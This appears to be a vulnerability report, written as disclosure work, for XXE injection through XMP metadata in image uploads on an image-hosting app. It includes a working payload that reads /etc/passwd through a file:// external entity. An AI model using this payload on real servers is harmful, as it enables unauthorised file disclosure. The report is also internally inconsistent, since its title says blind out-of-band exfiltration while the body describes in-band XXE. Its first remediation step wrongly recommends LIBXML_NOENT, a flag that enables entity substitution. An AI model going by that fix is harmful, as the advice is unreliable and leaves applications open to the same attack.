## Title
Blind XXE via JPEG XMP Metadata Injection (Informatica OOB Exfiltration)

## Description
**Affected URL:** https://images.pwnedbox.site/index.php

The NexusHub application allows users to upload a profile avatar image
(JPEG/PNG) through the Account Settings page. The server parses XMP
metadata embedded in the uploaded image. XMP is an XML-based metadata
format, and the server's XML parser processes external entity
declarations without restriction.

By embedding a malicious DOCTYPE with a file:// external entity inside
the XMP metadata block of an uploaded file, an attacker can read
arbitrary local files from the server. The expanded entity value is
reflected back in the JSON response under the "metadata" field, making
this a Classic (in-band) XXE triggered through image metadata parsing.

## Steps to Reproduce
1. Log in to NexusHub at https://images.pwnedbox.site/ and navigate
   to Settings → Profile.
2. Upload any JPEG image as an avatar and intercept the POST request
   to /index.php in Burp Suite.
   Normal request:
   - Content-Type: application/xml (XMP metadata block sent directly)
   - Body: standard XMP/RDF block with <?xpacket ...?> wrapper,
     <x:xmpmeta>, <rdf:RDF>, <rdf:Description> structure
3. Send the intercepted request to Repeater.
4. Replace the XMP body with the following XXE payload injected into
   the XMP metadata block:
   <?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>
   <!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
   <x:xmpmeta xmlns:x="adobe:ns:meta/">
     <rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">
       <rdf:Description rdf:about=""
         xmlns:dc="http://purl.org/dc/elements/1.1/">
         <dc:creator>&payload;</dc:creator>
         <dc:description>Profile avatar</dc:description>
       </rdf:Description>
     </rdf:RDF>
   </x:xmpmeta>
   <?xpacket end="w"?>
5. Send the request. The full contents of /etc/passwd are returned
   in the "metadata" field of the JSON response.

## POC (Proof of Concept)
<img width="1920" height="1027" alt="1" src="https://github.com/user-attachments/assets/acae95d7-d10f-4308-a230-a3bfc036ce1d" />
<img width="1920" height="1030" alt="2" src="https://github.com/user-attachments/assets/13ed46e5-1b7c-4309-928b-abf2547e6330" />

## Impact
An attacker can read arbitrary local files from the server by embedding
external entity references inside the XMP metadata block of an uploaded
image. The full /etc/passwd was retrieved via the metadata field in the
response. This vector is non-obvious as the injection point is image
metadata rather than a form field or API parameter.

## Remediation
1. Disable external entity processing when parsing XMP/XML metadata —
   use LIBXML_NOENT | LIBXML_NONET flags and disable DOCTYPE loading.
2. Use a dedicated image metadata library that sanitizes XMP content
   before parsing (e.g. strip DOCTYPE declarations at the raw string
   level before passing to the XML parser).
3. Do not reflect raw parsed metadata values in API responses.
